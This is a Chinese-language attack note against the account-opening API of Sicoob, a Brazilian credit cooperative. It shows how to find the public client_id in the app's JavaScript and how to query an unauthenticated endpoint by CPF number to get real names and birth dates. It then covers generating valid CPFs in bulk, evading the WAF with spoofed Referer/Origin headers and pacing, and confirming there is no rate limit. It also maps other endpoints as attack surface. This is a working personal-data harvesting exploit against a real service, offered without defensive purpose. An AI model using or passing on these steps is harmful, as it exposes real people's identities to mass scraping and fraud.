适用：Sicoob Facaparte（faca-parte）开户 H5 后端。

判据：
1) 抓 fap-webview.sicoob.com.br 的 main-es2015.*.js，搜 client_id / urlApi / contextApi，常见 environment：
   {production:true, contextApi:"/faca-parte/publico/v3", urlApi:"https://api.sisbr.com.br/sicoob/externo", client_id:"faca-parte-externo"}
2) 探测：GET https://api.sisbr.com.br/sicoob/externo/faca-parte/publico/v3/receitas/11144477735?forcarConsulta=false -H "client_id: faca-parte-externo"
   200 + {"nome":"...","dataNascimento":<ms>} = 命中；forcarConsulta=true 也生效。

批量：
- CPF 校验位算法生成：9位基号 → d1=(sum(d[i]*(10-i)) *10)%11, >=10 记0；再加 d2 同法权重11起。
- 顺序请求，间隔 ≥3s，加 Referer/Origin: https://fap-webview.sicoob.com.br/ + Accept: application/json 可把后端 WAF(500 "A URL requisitada foi rejeitada") 拒绝率从 ~40% 降到 ~10%。
- 实测 40 个随机合法 CPF 命中 8 条真名(20%)；X-Ratelimit-Remaining 恒为 98，无有效限流。

边界：
- 同网关 POST /v3/cidades 零鉴权返回全国城市字典(200)；GET 同类路由 405。
- /localidades、/tipos-renda、/cadastros 均 500 被 WAF 拒；/receitas 不支持 POST 批量体；无写/无文件/无 RCE 面，权限上限=只读 PII。